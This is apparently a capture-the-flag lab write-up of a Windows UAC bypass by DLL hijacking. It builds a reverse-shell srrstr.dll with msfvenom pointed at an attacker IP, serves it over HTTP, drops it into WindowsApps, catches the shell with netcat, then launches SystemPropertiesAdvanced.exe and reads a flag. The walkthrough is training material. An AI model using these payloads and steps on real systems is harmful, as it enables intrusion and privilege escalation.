
#### Checking Current User

```bash
C:\Users\sarah>whoami /user

USER INFORMATION
----------------

User Name         SID
================= ==============================================
winlpe-ws03\sarah S-1-5-21-3159276091-2191180989-3781274054-1002

```

#### Confirming Admin Group Membership

```bash
C:\Users\sarah> net localgroup administrators
Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
mrb3n
sarah
The command completed successfully.

```

#### Reviewing User Privileges

```bash

C:\users/sarah> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```


#### Confirming UAC is Enabled

There is no command-line version of the GUI consent prompt, so we will have to bypass UAC to execute commands with our privileged access token. First, let's confirm if UAC is enabled and, if so, at what level.

```bash
C:\Users\sarah>REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
```

```output
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System
    EnableLUA    REG_DWORD    0x1
```


#### Checking UAC Level

```bash
C:\Users\sarah>REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
```


```output
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System
    ConsentPromptBehaviorAdmin    REG_DWORD    0x5
```

The value of `ConsentPromptBehaviorAdmin` is `0x5`, which means the highest UAC level of `Always notify` is enabled. There are fewer UAC bypasses at this highest level.

#### Checking Windows Version

UAC bypasses leverage flaws or unintended functionality in different Windows builds. Let's examine the build of Windows we're looking to elevate on.

```bash

PS C:\Users\sarah> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0

```

This returns the build version 14393, which using [this](https://en.wikipedia.org/wiki/Windows_10_version_history) page we cross-reference to Windows release `1607`.

![[Pasted image 20250627002801.png]]


The [UACME](https://github.com/hfiref0x/UACME) project maintains a list of UAC bypasses, including information on the affected Windows build number, the technique used, and if Microsoft has issued a security update to fix it. Let's use technique number 54, which is stated to work from Windows 10 build 14393. This technique targets the 32-bit version of the auto-elevating binary `SystemPropertiesAdvanced.exe`. There are many trusted binaries that Windows will allow to auto-elevate without the need for a UAC consent prompt.

#### Reviewing Path Variable

Let's examine the path variable using the command `cmd /c echo %PATH%`. This reveals the default folders below. The `WindowsApps` folder is within the user's profile and writable by the user.

```bash
PS C:\Users\sarah> cmd /c echo %PATH%


C:\Windows\system32;C:\Windows;C:\Windows\System32\Wbem;C:\Windows\System32\WindowsPowerShell\v1.0\;C:\Users\sarah\AppData\Local\Microsoft\WindowsApps

```

We can potentially bypass UAC in this by using DLL hijacking by placing a malicious `srrstr.dll` DLL to `WindowsApps` folder, which will be loaded in an elevated context.

#### Generating Malicious srrstr.dll DLL

First, let's generate a DLL to execute a reverse shell.


```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.184 LPORT=8443 -f dll > srrstr.dll
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 324 bytes
Final size of dll file: 9216 bytes

```

#### Starting Python HTTP Server on Attack Host

Copy the generated DLL to a folder and set up a Python mini webserver to host it.

```bash
ali㉿kali)-[~/tools]
└─$ sudo python3 -m http.server 8080
[sudo] password for kali: 
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) 
```

#### Downloading DLL Target

Download the malicious DLL to the target system, and stand up a `Netcat` listener on our attack machine.
```bash

 curl http://10.10.14.184:8080/srrstr.dll -O "C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll"
```

#### Testing Connection

If we execute the malicious `srrstr.dll` file, we will receive a shell back showing normal user rights (UAC enabled). To test this, we can run the DLL using `rundll32.exe` to get a reverse shell connection.

```bash
C:\Users\sarah>rundll32 shell32.dll,Control_RunDLL C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll

```

we get our connection back

```bash
nc -lvnp 8443
listening on [any] 8443 ...
connect to [10.10.14.184] from (UNKNOWN) [10.129.133.146] 49675
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

```

```bash
C:\Users\sarah>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

#### Executing SystemPropertiesAdvanced.exe on Target Host

Before proceeding, we should ensure that any instances of the `rundll32` process from our previous execution have been terminated.

```bash
C:\Users\sarah>tasklist /svc | findstr "rundll32"
tasklist /svc | findstr "rundll32"
rundll32.exe                  6692 N/A                                         
rundll32.exe                  6344 N/A                                         
rundll32.exe                  4320 N/A                                         

C:\Users\sarah> taskkill /PID 6692 /         
 taskkill /PID 6692 /
ERROR: Invalid argument/option - '/'.
Type "TASKKILL /?" for usage.

C:\Users\sarah> taskkill /PID 6692/F     
 taskkill /PID 6692/F
ERROR: The process "6692/F" not found.

C:\Users\sarah> taskkill /PID 6692  /F
 taskkill /PID 6692  /F
SUCCESS: The process with PID 6692 has been terminated.

C:\Users\sarah>taskkill /PID 6344  /F
taskkill /PID 6344  /F
SUCCESS: The process with PID 6344 has been terminated.

C:\Users\sarah> taskkill /PID 4320  /F
 taskkill /PID 4320  /F
SUCCESS: The process with PID 4320 has been terminated.

```

Now, we can try the 32-bit version of `SystemPropertiesAdvanced.exe` from the target host.

```bash
C:\Users\sarah> C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe
```

lets check 
```bash
C:\Users\sarah>whoami
whoami
winlpe-ws03\sarah

C:\Users\sarah>cd Desktop
cd Desktop

C:\Users\sarah\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 54E0-FE54

 Directory of C:\Users\sarah\Desktop

06/04/2021  01:54 PM    <DIR>          .
06/04/2021  01:54 PM    <DIR>          ..
06/04/2021  01:55 PM                15 flag.txt
               1 File(s)             15 bytes
               2 Dir(s)  19,027,968,000 bytes free

C:\Users\sarah\Desktop>type flag.txt
type flag.txt
I_bypass3d_Uac!


```

